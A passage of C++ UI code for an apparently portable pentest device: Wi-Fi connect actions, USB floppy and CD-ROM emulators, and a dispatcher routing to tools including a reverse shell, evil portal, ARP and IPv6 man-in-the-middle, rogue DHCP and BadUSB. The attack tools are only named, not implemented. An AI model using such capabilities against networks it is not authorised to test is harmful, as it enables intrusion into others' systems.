            extras.push_back({tr("Past scans"), view::ICON_CH_DISCOVERY, [open_scans, ssid]() { open_scans(ssid); }});
            if (nmcli_ok) {
                const std::string profile = raw->library_cell(data_row, profile_col);
                const std::string connected = raw->library_cell(data_row, connected_col);
                if (!profile.empty()) {
                    extras.push_back({tr("Connect"), view::ICON_CH_WIFI, [raw, ssid]() {
                                          std::string err;
                                          if (platform::wifi_connect_known(ssid, err)) {
                                              raw->flash_status(tr("connected"));
                                          } else {
                                              raw->flash_status(err.empty() ? "connect failed" : err);
                                          }
                                      }});
                }
                if (connected == "yes") {
                    extras.push_back({tr("Disconnect"), view::ICON_WIFI_OFF, [raw]() {
                                          std::string err;
                                          if (platform::wifi_disconnect(err)) {
                                              raw->flash_status(tr("disconnected"));
                                          } else {
                                              raw->flash_status(err.empty() ? "disconnect failed" : err);
                                          }
                                      }});
                }
            }
            return extras;
        });
    return sheet;
}

std::unique_ptr<screen::KvxScreen> make_discovery_screen(viewmodel::BaseViewModel& vm, AssetManager& assets) {
    std::vector<MenuEntry> e;
    {
        MenuEntry entry{tr("Recon"), [&vm]() { vm.open_tool(ToolId::Recon); }, view::tool_icon(ToolId::Recon)};
        entry.launch_id = "tool:recon";
        e.push_back(std::move(entry));
    }
    for (const auto& item : model::discovery_entries()) {
        const ToolId tid = item.id;
        MenuEntry entry{tr(item.label), [&vm, tid]() { vm.open_tool(tid); }, view::tool_icon(tid)};
        if (const auto* d = model::find_tool(tid); d && d->key) {
            entry.launch_id = std::string("tool:") + d->key;
        }
        if (tid == ToolId::GpsScanBoth) {
            entry.inline_icons = {view::ICON_CH_BLE, view::ICON_CH_WIFI};
        }
        e.push_back(std::move(entry));
    }
    if (e.empty()) e.push_back({tr("(no discovery tools)"), [&vm]() { vm.go_back(); }});
    return make_options(vm, assets, tr("Discovery"), std::move(e));
}

// ---------------------------------------------------------------------------------------------
// USB floppy / CD-ROM emulators — pick an image with a nested-menu file browser, then
// bring the matching gadget up and poll its link state in a live info card. The card's
// worker is cancelled on Esc/back, which tears the gadget down.
// ---------------------------------------------------------------------------------------------

// List a directory as menu rows: "..", sub-dirs, then regular files whose lowercased
// name ends in `ext`. Files go to `serve_stage`; dirs re-open `browse_stage`.
std::vector<MenuEntry> dir_menu(VM& vm, ToolId id, const std::string& dir, const std::string& default_dir,
                                const std::string& ext, const std::string& browse_stage,
                                const std::string& serve_stage) {
    const fs::path here = dir.empty() ? fs::path(default_dir) : fs::path(dir);
    std::vector<MenuEntry> rows;
    rows.push_back(stage_entry(vm, id, tr(".. (up)"), browse_stage, here.parent_path().string()));
    std::error_code ec;
    std::vector<std::string> dirs, files;
    for (const auto& e : fs::directory_iterator(here, ec)) {
        const std::string name = e.path().filename().string();
        if (name.empty() || name[0] == '.') continue;  // skip hidden
        if (e.is_directory(ec)) {
            dirs.push_back(name);
        } else if (e.is_regular_file(ec)) {
            std::string low = name;
            for (char& c : low) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
            if (low.size() >= ext.size() && low.compare(low.size() - ext.size(), ext.size(), ext) == 0)
                files.push_back(name);
        }
    }
    std::sort(dirs.begin(), dirs.end());
    std::sort(files.begin(), files.end());
    for (const auto& d : dirs)
        rows.push_back(stage_entry(vm, id, d + "/", browse_stage, (here / d).string()));
    for (const auto& f : files)
        rows.push_back(stage_entry(vm, id, f, serve_stage, (here / f).string()));
    if (dirs.empty() && files.empty()) rows.push_back({sfmt(tr("(no %s files here)"), ext.c_str()), {}});
    return rows;
}

// A live-card worker that keeps a gadget up and reports its link state. `up` is
// retried (covers "switch still on Host" / UDC coming up) until it succeeds; `down`
// runs once when the user leaves. `ready_label` is shown while mounted on the host.
screen::InfoScreen::LiveWorkerFn gadget_worker(std::function<bool(std::string&)> up,
                                               std::function<void()> down,
                                               std::function<platform::massstorage::Status()> poll,
                                               std::string media_line, std::string ready_label,
                                               const char* esc_note) {
    return [up = std::move(up), down = std::move(down), poll = std::move(poll),
            media_line = std::move(media_line), ready_label = std::move(ready_label), esc_note](
               std::atomic<bool>& cancel, const screen::InfoScreen::PublishFn& publish) {
        using LS = platform::massstorage::LinkState;
        const screen::InfoScreen::Fields fields{{N_("Media"), media_line}, {"Esc", tr(esc_note)}};
        auto nap = [&](int tenths) {
            for (int i = 0; i < tenths && !cancel.load(); ++i)
                std::this_thread::sleep_for(std::chrono::milliseconds(100));
        };
        bool started = false;
        while (!cancel.load()) {
            if (!started) {
                std::string err;
                if (up(err)) {
                    started = true;
                } else {
                    publish(fields, err.empty() ? tr("Waiting for the computer…") : err,
                            view::StatusPillKind::Busy);
                    nap(10);
                    continue;
                }
            }
            const platform::massstorage::Status s = poll();
            const char* label = nullptr;
            view::StatusPillKind kind = view::StatusPillKind::Busy;
            switch (s.state) {
            case LS::Ready: label = tr(ready_label.c_str()); kind = view::StatusPillKind::Ok; break;
            case LS::Handshake: label = tr("Linking…"); break;
            case LS::Waiting: label = tr("Connect the cable to the PC"); break;
            default: label = tr("Starting…"); break;
            }
            publish(fields, label, kind);
            nap(3);
        }
        if (started) down();
    };
}

Screen make_floppy_emu(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::FloppyEmu;
    using Geom = platform::floppy::Geom;
    if (st.name.empty()) {
        return make_options(vm, assets, tr("Floppy Emulator"),
                            {stage_entry(vm, id, tr("Insert floppy (read/write)"), "browse_rw"),
                             stage_entry(vm, id, tr("Insert floppy (write-protected)"), "browse_ro"),
                             stage_entry(vm, id, tr("Create blank 1.44M floppy"), "ask1440"),
                             stage_entry(vm, id, tr("Create blank 720K floppy"), "ask720"),
                             stage_entry(vm, id, tr("Help"), "help")});
    }
    if (st.name == "help")
        return make_info(vm, assets, tr("Floppy Emulator"),
                         tr("Serves a raw floppy image (.img) to a PC as a real USB floppy drive.\n\n"
                            "The image must be exactly 1.44M (1,474,560 bytes) or 720K. Use Create to make "
                            "a blank formatted one.\n\nSet the side USB switch to Slave and plug the right "
                            "USB-C port into the PC. Esc stops sharing."));
    if (st.name == "ask1440")
        return ask_then(vm, assets, id, tr("New 1.44M floppy"), tr("name, e.g. disk.img"), "", "mk1440");
    if (st.name == "ask720")
        return ask_then(vm, assets, id, tr("New 720K floppy"), tr("name, e.g. disk.img"), "", "mk720");
    if (st.name == "mk1440" || st.name == "mk720") {
        if (st.arg.empty()) return make_floppy_emu(vm, assets, {});
        std::string path, err;
        const bool ok = platform::floppy::create_image(
            st.arg, st.name == "mk720" ? Geom::F720 : Geom::F1440, path, err);
        if (!ok) return make_info(vm, assets, tr("Floppy Emulator"), "Could not create image:\n" + err);
        // Offer to mount the fresh image right away.
        return make_options(vm, assets, sfmt(tr("Created %s"), fs::path(path).filename().c_str()),
                            {stage_entry(vm, id, tr("Insert now (read/write)"), "serve_rw", path),
                             stage_entry(vm, id, tr("Insert now (write-protected)"), "serve_ro", path),
                             stage_entry(vm, id, tr("Not now"), "")});
    }
    if (st.name == "browse_rw")
        return make_options(vm, assets, tr("Pick .img (read/write)"),
                            dir_menu(vm, id, st.arg, platform::floppy::images_dir(), ".img", "browse_rw",
                                     "serve_rw"));
    if (st.name == "browse_ro")
        return make_options(vm, assets, tr("Pick .img (write-protected)"),
                            dir_menu(vm, id, st.arg, platform::floppy::images_dir(), ".img", "browse_ro",
                                     "serve_ro"));
    if (st.name == "serve_rw" || st.name == "serve_ro") {
        if (Screen need = require_root_session(vm, assets, id, st.name + ":" + st.arg); need) return need;
        const bool ro = st.name == "serve_ro";
        const std::string path = st.arg;
        std::error_code ec;
        const auto size = fs::file_size(path, ec);
        if (ec || (size != platform::floppy::kBytes1440 && size != platform::floppy::kBytes720))
            return make_info(vm, assets, tr("Floppy Emulator"),
                             "Not a floppy image. The file must be exactly 1.44M (1,474,560 bytes) "
                             "or 720K (737,280 bytes).");
        const Geom geom = size == platform::floppy::kBytes720 ? Geom::F720 : Geom::F1440;
        const std::string name = fs::path(path).filename().string();
        return make_info_card(
            vm, assets, ro ? tr("Floppy (write-protected)") : tr("Floppy (read/write)"),
            gadget_worker([path, ro, geom](std::string& e) { return platform::floppy::start(path, ro, geom, e); },
                          []() { std::string e; platform::floppy::stop(e); },
                          []() { return platform::floppy::status(); }, name,
                          N_("Host sees a floppy drive"), N_("Stops sharing")));
    }
    return make_info(vm, assets, tr("Floppy Emulator"), "Unknown step");
}

Screen make_cdrom_emu(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::CdromEmu;
    if (st.name.empty())
        return make_options(vm, assets, tr("CD-ROM Emulator"),
                            {stage_entry(vm, id, tr("Insert disc"), "browse"),
                             stage_entry(vm, id, tr("Help"), "help")});
    if (st.name == "help")
        return make_info(vm, assets, tr("CD-ROM Emulator"),
                         tr("Serves an .iso to a PC as a real USB CD-ROM drive (read-only).\n\nSet the side "
                            "USB switch to Slave and plug the right USB-C port into the PC. To swap discs, "
                            "press Esc and pick another. Esc stops sharing."));
    if (st.name == "browse")
        return make_options(vm, assets, tr("Pick an .iso"),
                            dir_menu(vm, id, st.arg, platform::massstorage::images_dir(), ".iso", "browse",
                                     "serve"));
    if (st.name == "serve") {
        if (Screen need = require_root_session(vm, assets, id, "serve:" + st.arg); need) return need;
        const std::string path = st.arg;
        const std::string name = fs::path(path).filename().string();
        auto up = [path](std::string& e) {
            platform::massstorage::Backing b;
            b.kind = platform::massstorage::Kind::Iso;
            b.path = path;
            b.read_only = true;
            return platform::massstorage::start({b}, e);
        };
        return make_info_card(
            vm, assets, "CD-ROM",
            gadget_worker(std::move(up), []() { std::string e; platform::massstorage::stop(e); },
                          []() { return platform::massstorage::status(); }, name,
                          N_("Host sees a CD-ROM drive"),
                          N_("Stops sharing. Eject the disc on the computer first.")));
    }
    return make_info(vm, assets, tr("CD-ROM Emulator"), "Unknown step");
}

std::unique_ptr<screen::KvxScreen> make_tool_run_screen(viewmodel::BaseViewModel& vm, AssetManager& assets) {
    const ToolId id = vm.active_tool_id();
    const std::string param = vm.tool_param();
    const Stage st = parse_stage(param);

    switch (id) {
    case ToolId::MyNetworks: return make_my_networks(vm, assets, st);
    case ToolId::DiscoveredNetworks: return make_discovered_networks(vm, assets, st);
    case ToolId::DiscoveredDevices: return make_discovered_devices(vm, assets, st);
    case ToolId::WifiRadio: return std::make_unique<screen::RadioScreen>(vm, assets);
    // --- Net -----------------------------------------------------------------------------
    case ToolId::NetToolkit: return make_net_toolkit(vm, assets, st);
    case ToolId::ScanHosts: return make_scan_hosts(vm, assets, param);
    case ToolId::NetAnalyzer:
        // "ask_caps" (sent by the STAT tab's K key) runs the net-caps password
        // prompt first; the tool otherwise opens degraded and elevates on demand.
        if (param == "ask_caps" && !platform::net_helpers_ready())
            return ask_net_caps(vm, assets, id, "");
        return std::make_unique<screen::NetAnalyzerScreen>(vm, assets);
    case ToolId::ListenTcp:
    case ToolId::ClientTcp:
    case ToolId::Telnet: return make_tcp_tool(vm, assets, id, st);
    case ToolId::Socks4: return make_run(vm, assets, tr("SOCKS4 Proxy"), socks4_worker(param));
    case ToolId::LanWatch: return make_run(vm, assets, tr("LAN Watch"), lan_watch_worker());
    case ToolId::PineapHunter: return make_pineap_hunter(vm, assets);
    case ToolId::OpenNetworks: return make_open_networks(vm, assets, st);
    case ToolId::ApDetail: return make_ap_detail(vm, assets, st);
    case ToolId::FileShare:
        return std::make_unique<screen::FileShareScreen>(vm, assets);
    case ToolId::DeadDrop:
        return make_run(vm, assets, tr("WiFi Dead Drop"), http_share_worker(ensure_subdir("dead-drop"), true, "Dead Drop"));
    case ToolId::Roku: return make_roku(vm, assets, st);
    case ToolId::HidRemote: return std::make_unique<screen::HidRemoteScreen>(vm, assets);
    case ToolId::UsbBadUsb:
        return std::make_unique<screen::HidRemoteScreen>(vm, assets,
                                                         screen::HidRemoteScreen::Seed::BadUsbUsb);
    case ToolId::BleBadBle:
        return std::make_unique<screen::HidRemoteScreen>(vm, assets,
                                                         screen::HidRemoteScreen::Seed::BadUsbBle);
    case ToolId::UsbMassStorage: return std::make_unique<screen::MassStorageScreen>(vm, assets);
    case ToolId::FloppyEmu: return make_floppy_emu(vm, assets, st);
    case ToolId::CdromEmu: return make_cdrom_emu(vm, assets, st);
    case ToolId::WireGuard: return make_wireguard(vm, assets, st);
    case ToolId::Printer: return make_printer(vm, assets, st);
    case ToolId::UpnpList: return make_upnp_list(vm, assets);
    case ToolId::HoneyPot: return make_honeypot(vm, assets, st);
    case ToolId::SshHint: return make_info(vm, assets, "SSH", tr("Use the launcher SSH client"));
    case ToolId::LootConsole: return make_loot_console(vm, assets, st);
    case ToolId::CheckHandshakes: return make_check_handshakes(vm, assets, st);
    case ToolId::NtlmClean: return make_ntlm_clean(vm, assets, st);
    case ToolId::SmbStatus: return make_smb_status(vm, assets, st);
    case ToolId::SipOptions: return make_sip_options(vm, assets, st);
    case ToolId::LdapRead: return make_ldap_read(vm, assets, st);
    case ToolId::WebCrawler: return make_web_crawler(vm, assets, st);
    case ToolId::Cctv: return make_cctv(vm, assets, st);
    case ToolId::NetResponder: return make_responder(vm, assets, st);
    case ToolId::NetReverseShell: return make_reverse_shell(vm, assets, st);
    case ToolId::NetEapSniff: return make_eap_sniff(vm, assets, st);
    case ToolId::NetSsdpPoison: return make_ssdp_poison(vm, assets, st);
    case ToolId::NetSmbEnum: return make_smb_enum(vm, assets, st);
    case ToolId::NetSwitchDns: return make_switch_dns(vm, assets, st);
    case ToolId::NetRogueDhcp: return make_rogue_dhcp(vm, assets, st);
    case ToolId::NetIpv6RaMitm: return make_ipv6_ra_mitm(vm, assets, st);
    case ToolId::NetArpMitm: return make_arp_mitm(vm, assets, st);
    case ToolId::NetReverseTunnel: return make_reverse_tunnel(vm, assets, st);
    case ToolId::WifiChangeMac: return make_change_mac(vm, assets, st);
    case ToolId::WifiSniffer: return make_wifi_sniffer(vm, assets, st);
    case ToolId::WifiHandshake: return make_wifi_handshake(vm, assets, st);
    case ToolId::WifiEvilPortal: return make_evil_portal(vm, assets, st);
    case ToolId::WifiPassRecovery: return make_pass_recovery(vm, assets, st);
    case ToolId::WifiProbes: return make_wifi_probes(vm, assets, st);
    case ToolId::WifiKvxgotchi: return make_kvxgotchi(vm, assets, st);
    case ToolId::BleIBeacon: return make_ibeacon(vm, assets, st);
    case ToolId::InstallTools: return make_install_tools(vm, assets, st);

    // --- BLE -----------------------------------------------------------------------------
    case ToolId::BleScan:
        return make_ble_wall(vm, assets, id, param, BleMode::Scan, "BLE Scan", "ble-scan");
    case ToolId::BleHunter:
        // Unified device list (same table as Scan / Wall / Recon): names or MAC,
        // type badge, OUI vendor in the detail, sorted by signal (closest first).
        return make_ble_wall(vm, assets, id, param, BleMode::Hunter, "BLE Hunter", "ble-hunter");
    case ToolId::BleSniffer:
        return make_ble_wall(vm, assets, id, param, BleMode::Sniffer, "BLE Sniffer", "ble-sniffer");
    case ToolId::WallOfFlipper:
        return make_ble_wall(vm, assets, id, param, BleMode::Flipper, "Wall Of Flipper", "ble-flipper");
    case ToolId::WallOfAirtag:
        return make_ble_wall(vm, assets, id, param, BleMode::Airtag, "Wall Of Airtag", "ble-airtag");
    case ToolId::SkimmerDetector:
        return make_ble_wall(vm, assets, id, param, BleMode::Skimmer, "Skimmer Detector", "ble-skimmer");
    case ToolId::DroneId:
        return make_ble_wall(vm, assets, id, param, BleMode::DroneId, "Drone ID (BLE)", "ble-drone");
    case ToolId::BleDisconnect: return make_ble_disconnect(vm, assets);
    case ToolId::NinebotStatus:
        if (Screen need = require_ble_radio(vm, assets, id, param); need) return need;
        return make_info_card(vm, assets, "Ninebot Status",
                              ble_status_info_worker("ninebot", "6e400001-b5a3-f393-e0a9-e50e24dcca9e"));
    case ToolId::AmiiboStatus:
        if (Screen need = require_ble_radio(vm, assets, id, param); need) return need;
        return make_info_card(vm, assets, "Amiibolink Status", ble_status_info_worker("amiibo", ""));
    case ToolId::Pn532Status:
        if (Screen need = require_ble_radio(vm, assets, id, param); need) return need;
        return make_info_card(vm, assets, "PN532-BLE Status", ble_status_info_worker("pn532", ""));
    case ToolId::ChameleonStatus:
        if (Screen need = require_ble_radio(vm, assets, id, param); need) return need;
        return make_info_card(vm, assets, "Chameleon Status", ble_status_info_worker("chameleon", ""));

    // --- Tools leftovers -----------------------------------------------------------------
    case ToolId::Dtmf: return make_dtmf(vm, assets, st);
    case ToolId::TextToSam: return make_text2sam(vm, assets);
    case ToolId::Morse: return make_morse(vm, assets, st);
    case ToolId::Microphone: return make_microphone(vm, assets, st);
    case ToolId::Mqtt: return make_mqtt(vm, assets, st);
    case ToolId::LlmChat: return make_llm(vm, assets, st);

    // --- Everyday apps -------------------------------------------------------------------
    case ToolId::Calculator:
        return make_info(vm, assets, tr("Calculator"), tr("Open Tools > Calculator"));
    case ToolId::Elements: return make_elements(vm, assets, st);
    case ToolId::PocketCvss: return make_pocket_cvss(vm, assets, st);
    case ToolId::Dictionary:
        return make_info(vm, assets, tr("Dictionary"), tr("Open Tools > Dictionary"));
    case ToolId::MediaPlayer: return make_media_player(vm, assets, st);
    case ToolId::WorldRadio: {
        if (st.name.empty() || st.name == "home") {
            return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Home);
        }
        if (st.name == "search") {
            std::vector<MenuEntry> e;
            e.push_back({tr("By name"), [&vm]() { nav(vm, ToolId::WorldRadio, "qname"); }, view::ICON_CH_DISCOVERY});
            e.push_back({tr("By place"), [&vm]() { nav(vm, ToolId::WorldRadio, "qplace"); }, view::ICON_PDA_WORLD});
            e.push_back({tr("By tag"), [&vm]() { nav(vm, ToolId::WorldRadio, "qtag"); }, view::ICON_BADGE_STAR});
            e.push_back({tr("Country List"),
                         [&vm]() {
                             platform::world_radio_session_ensure();
                             auto& sess = platform::world_radio_session();
                             sess.need_countries = true;
                             nav(vm, ToolId::WorldRadio, "countries");
                         },
                         view::ICON_PDA_WORLD});
            return make_options(vm, assets, tr("Search"), std::move(e));
        }
        if (st.name == "countries") {
            return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Countries);
        }
        if (st.name == "qname" || st.name == "qplace" || st.name == "qtag") {
            const std::string mode = st.name == "qname" ? "name" : st.name == "qplace" ? "place" : "tag";
            const char* hint = mode == "name"    ? tr("Station name")
                               : mode == "place" ? tr("Country or ISO2")
                                                 : tr("Tag (jazz, news…)");
            return make_prompt(vm, assets, tr("Search"), hint, "", [&vm, mode](const std::string& q) {
                auto query = q;
                while (!query.empty() && query.front() == ' ') query.erase(query.begin());
                while (!query.empty() && query.back() == ' ') query.pop_back();
                if (query.empty()) {
                    nav(vm, ToolId::WorldRadio, "search");
                    return;
                }
                platform::world_radio_session_ensure();
                auto& sess = platform::world_radio_session();
                sess.results_mode = mode;
                sess.results_query = query;
                sess.results_title = query;
                sess.results.clear();
                sess.results_offset = 0;
                sess.results_has_more = false;
                sess.pending_append = false;
                sess.need_search = true;
                sess.results_loading = true;
                nav(vm, ToolId::WorldRadio, "results");
            });
        }
        if (st.name == "results") {
            return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Results);
        }
        if (st.name == "globe") {
            return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Globe);
        }
        if (st.name == "fav") {
            return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Favorites);
        }
        if (st.name == "settings") {
            return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Settings);
        }
        return std::make_unique<screen::WorldRadioScreen>(vm, assets, screen::WorldRadioMode::Home);
    }
    case ToolId::IButtonHint: return make_info(vm, assets, "iButton", tr("Needs a 1-Wire accessory."));
    case ToolId::FilesBrowser: return make_files_browser(vm, assets, st);
    case ToolId::FilesShareHint:
        return std::make_unique<screen::FileShareScreen>(vm, assets);
    case ToolId::IrUse: return make_ir_use(vm, assets, st);
    case ToolId::IrLearn: return make_ir_learn(vm, assets, st);
    case ToolId::IrBrowse: return make_ir_browse(vm, assets, st);
    case ToolId::IrRead: return make_run(vm, assets, tr("IR Read"), ir_read_worker());
    case ToolId::IrConfig: return make_ir_config(vm, assets, st);
    case ToolId::IrFavorites: return make_ir_favorites(vm, assets, st);
    case ToolId::TvBGone: return make_tv_b_gone(vm, assets, st);
    case ToolId::TagTinker: return make_tagtinker(vm, assets, st);
    case ToolId::IrCarrier: return make_ir_carrier(vm, assets);
    case ToolId::WifiMonitorAdapter: return make_wifi_monitor_adapter(vm, assets);
    case ToolId::WifiAnalyzer:
        // "ask_caps" (STAT/DHCP/ARP/VLAN K key) runs the net-caps password prompt;
        // onboard channel scan itself does not need the helper.
        if (param == "ask_caps" && !platform::net_helpers_ready())
            return ask_net_caps(vm, assets, id, "");
        // HackberryPi: a USB monitor adapter is selected but the helper cannot use it yet —
        // ask for the password once instead of silently falling back to the onboard scan.
        if (ui::kLarge && monitor_adapter_selected() && !platform::net_helpers_ready())
            return ask_net_caps(vm, assets, id, "");
        return make_wifi_analyzer(vm, assets);
    case ToolId::WifiConnect: return make_wifi_connect(vm, assets, st);
    case ToolId::WifiDisconnect: return make_wifi_disconnect(vm, assets, st);
    case ToolId::WifiAp: return make_wifi_ap(vm, assets, st);
    case ToolId::WifiApInfo:
        // Client scan needs the wifimon helper when a USB monitor adapter is selected.
        if (monitor_adapter_selected() && !platform::net_helpers_ready())
            return ask_net_caps(vm, assets, id, param);
        return make_wifi_ap_info(vm, assets);
    case ToolId::WifiJamDetect:
        if (ui::kLarge && monitor_adapter_selected() && !platform::net_helpers_ready())
            return ask_net_caps(vm, assets, id, param);
        return make_jam_detect(vm, assets);
    case ToolId::WifiDeauthIds:
        if (monitor_adapter_selected() && !platform::net_helpers_ready())
            return ask_net_caps(vm, assets, id, param);
        return make_run(vm, assets, "Deauth IDS", deauth_ids_worker());
    case ToolId::BadUsbHunter: return make_badusb_hunter(vm, assets);

    // --- Scripts / PC Connect / GPS / Modules / accessory --------------------------------
    case ToolId::ScriptsRunner: return make_scripts(vm, assets, st);
    case ToolId::PcConnectHowTo: return make_pcconnect_howto(vm, assets);
    case ToolId::PcConnectNeeds: return make_pcconnect_needs(vm, assets);
    case ToolId::PcConnectScripts: return make_pcconnect_scripts(vm, assets, st);
    case ToolId::PcConnectExport: return make_pcconnect_export(vm, assets);
    case ToolId::PcConnectDevices:
        if (Screen s = make_pcconnect_tool_screen(vm, assets, id, param)) return s;
        break;
    case ToolId::GpsMap:
    case ToolId::GpsCaptures:
    case ToolId::GpsLive:
    case ToolId::GpsWardrivingMenu:
    case ToolId::GpsScanWifi:
    case ToolId::GpsScanBle:
    case ToolId::GpsScanBoth:
    case ToolId::GpsWdConfig:
    case ToolId::GpsWdMaster:
    case ToolId::GpsSiteSurvey:
    case ToolId::GpsTracker:
    case ToolId::Recon:
    case ToolId::GpsConfigMenu:
    case ToolId::GpsStatus:
    case ToolId::GpsSource:
    case ToolId::GpsHardware:
    case ToolId::GpsNmeaPath:
    case ToolId::GpsBaud:
    case ToolId::GpsFolder:
        if (Screen s = make_gps_tool_screen(vm, assets, id, param)) return s;
        break;
    case ToolId::UhfScan:
    case ToolId::UhfDetails:
    case ToolId::UhfRead:
    case ToolId::UhfReadPaste:
    case ToolId::UhfReadRun:
    case ToolId::UhfWrite:
    case ToolId::UhfWriteEpc:
    case ToolId::UhfWriteUser:
    case ToolId::UhfWriteAccess:
    case ToolId::UhfWriteRun:
    case ToolId::UhfClone:
    case ToolId::UhfLocate:
    case ToolId::UhfLibrary:
    case ToolId::UhfLibImportJson:
    case ToolId::UhfLockKill:
    case ToolId::UhfLockRun:
    case ToolId::UhfKill:
    case ToolId::UhfKillConfirm:
    case ToolId::UhfSettings:
    case ToolId::UhfSetRegion:
    case ToolId::UhfAboutRegion:
    case ToolId::UhfSetPower:
    case ToolId::UhfSetSession:
    case ToolId::UhfSetQ:
    case ToolId::UhfSetTimeout:
    case ToolId::UhfSetLowBat:
    case ToolId::UhfSetUart:
    case ToolId::UhfSetName:
    case ToolId::UhfSetNotes:
    case ToolId::UhfInfo:
    case ToolId::UhfDebug:
        if (Screen s = make_uhf_tool_screen(vm, assets, id, param)) return s;
        break;
    case ToolId::UartShell: return make_uart_shell(vm, assets, st);
    case ToolId::BusScan: return make_bus_scan(vm, assets);
    case ToolId::UnitScrollStatus: return make_unit_scroll(vm, assets);
    case ToolId::None:
    case ToolId::Count: break;
    default: {
        if (auto cap = make_cap_tool_screen(vm, assets, id, param)) return cap;
        break;
    }
    }
    if (auto cap = make_cap_tool_screen(vm, assets, id, param)) return cap;
    return make_none(vm, assets, st);
}

} // namespace app
